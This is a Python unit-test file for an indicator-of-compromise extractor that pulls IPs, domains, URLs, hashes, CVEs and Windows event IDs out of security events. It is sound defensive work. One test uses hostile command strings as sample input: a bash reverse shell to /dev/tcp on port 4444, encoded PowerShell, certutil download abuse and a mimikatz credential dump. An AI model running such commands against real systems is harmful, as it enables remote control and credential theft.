"""Unit tests for the deterministic IOC extractor (no network, no LLM)."""
from __future__ import annotations

from ai.ioc_extractor import (
    IOCBundle,
    extract_iocs_from_events,
    render_extracted_indicators,
)
from ai.schemas.outputs import EventContext, EvidenceItem


def event(event_id: str = "e1", **overrides: object) -> EventContext:
    payload: dict[str, object] = {
        "id": event_id,
        "occurred_at": "2026-12-02T14:01:10Z",
        "event_category": "authentication_failure",
        "rule_id": "5710",
        "rule_level": 10,
        "rule_description": "sshd: authentication failure",
    }
    payload.update(overrides)
    return EventContext.model_validate(payload)


def test_public_and_private_ipv4_are_separated_and_ports_stripped() -> None:
    bundle = extract_iocs_from_events(
        [
            event(
                src_ip="8.8.8.8:443",
                dst_ip="10.0.0.5",
                rule_description="connect 8.8.8.8:443 to 10.0.0.5 and 192.168.1.10",
            )
        ]
    )
    assert bundle.public_ips == ("8.8.8.8",)
    assert set(bundle.private_or_reserved_ips) == {"10.0.0.5", "192.168.1.10"}


def test_deduplicates_preserving_first_seen_order() -> None:
    bundle = extract_iocs_from_events(
        [
            event("e1", src_ip="8.8.8.8"),
            event("e2", src_ip="1.1.1.1"),
            event("e3", rule_description="again 8.8.8.8 and 1.1.1.1"),
        ]
    )
    assert bundle.public_ips == ("8.8.8.8", "1.1.1.1")


def test_ipv6_public_and_private() -> None:
    bundle = extract_iocs_from_events(
        [
            event(
                rule_description=(
                    "source 2001:4860:4860::8888 and internal fe80::1 "
                    "and fd00::2"
                )
            )
        ]
    )
    assert "2001:4860:4860::8888" in bundle.public_ips
    assert {"fe80::1", "fd00::2"} <= set(bundle.private_or_reserved_ips)


def test_version_strings_are_not_treated_as_ips() -> None:
    bundle = extract_iocs_from_events(
        [event(rule_description="agent version 1.2.3.4 build 9.9.9.9")]
    )
    assert bundle.public_ips == ()
    assert bundle.private_or_reserved_ips == ()


def test_domains_and_urls_exclude_executable_extensions() -> None:
    bundle = extract_iocs_from_events(
        [
            event(
                rule_description=(
                    "beacon to evil.example.com and https://evil.example.com/a "
                    "download payload.exe update.ps1 lib.dll config.json script.py"
                )
            )
        ]
    )
    assert "evil.example.com" in bundle.domains
    assert bundle.urls == ("https://evil.example.com/a",)
    for blocked in ("payload.exe", "update.ps1", "lib.dll", "config.json", "script.py"):
        assert blocked not in bundle.domains


def test_hashes_and_cves_are_normalized() -> None:
    md5 = "d41d8cd98f00b204e9800998ecf8427e"
    sha1 = "da39a3ee5e6b4b0d3255bfef95601890afd80709"
    sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    bundle = extract_iocs_from_events(
        [
            event(
                rule_description=(
                    f"hash {md5.upper()} {sha1} {sha256} cve-2024-12345 "
                    "CVE-2021-44228"
                )
            )
        ]
    )
    assert bundle.md5 == (md5,)
    assert bundle.sha1 == (sha1,)
    assert bundle.sha256 == (sha256,)
    assert bundle.cves == ("CVE-2024-12345", "CVE-2021-44228")


def test_high_signal_windows_event_ids_are_extracted() -> None:
    bundle = extract_iocs_from_events(
        [
            event(
                "e1",
                rule_description="Windows Event ID: 4625 and EventID=4688 and Event ID: 1102",
            ),
            event("e2", rule_id="7045"),
        ]
    )
    assert set(bundle.windows_event_ids) == {"4625", "4688", "1102", "7045"}


def test_suspicious_artifacts_use_fixed_labels_only() -> None:
    bundle = extract_iocs_from_events(
        [
            event(
                rule_description=(
                    "powershell -enc SQBFAFgA and certutil -urlcache and "
                    "mimikatz sekurlsa and bash -i >& /dev/tcp/8.8.8.8/4444"
                )
            )
        ]
    )
    assert {
        "encoded_powershell",
        "lolbin",
        "lsass_dump",
        "reverse_shell",
    } <= set(bundle.suspicious_artifacts)
    # Labels, never the raw attacker command text.
    assert all(" " not in label for label in bundle.suspicious_artifacts)


def test_evidence_fields_are_scanned() -> None:
    bundle = extract_iocs_from_events(
        [],
        [
            EvidenceItem(
                id="ev1",
                event_id="e1",
                evidence_type="security_event",
                description="callback to https://c2.example.net/drop",
                artifact_data={"sha256": "a" * 64},
            )
        ],
    )
    assert bundle.urls == ("https://c2.example.net/drop",)
    assert bundle.sha256 == ("a" * 64,)


def test_type_counts_and_total() -> None:
    bundle = extract_iocs_from_events([event(src_ip="8.8.8.8", rule_description="CVE-2020-1234")])
    counts = bundle.type_counts()
    assert counts["public_ips"] == 1
    assert counts["cves"] == 1
    assert bundle.total_count == sum(counts.values())


def test_empty_input_returns_empty_bundle() -> None:
    bundle = extract_iocs_from_events([])
    assert bundle == IOCBundle()
    assert bundle.total_count == 0


def test_render_is_deterministic_and_escaped() -> None:
    bundle = IOCBundle(
        public_ips=("8.8.8.8",),
        urls=("https://example.com/a?x=1&y=<tag>",),
    )
    first = render_extracted_indicators(bundle)
    second = render_extracted_indicators(bundle)
    assert first == second
    assert first.startswith("<extracted_indicators")
    assert first.rstrip().endswith("</extracted_indicators>")
    assert "&amp;" in first
    assert "&lt;tag&gt;" in first
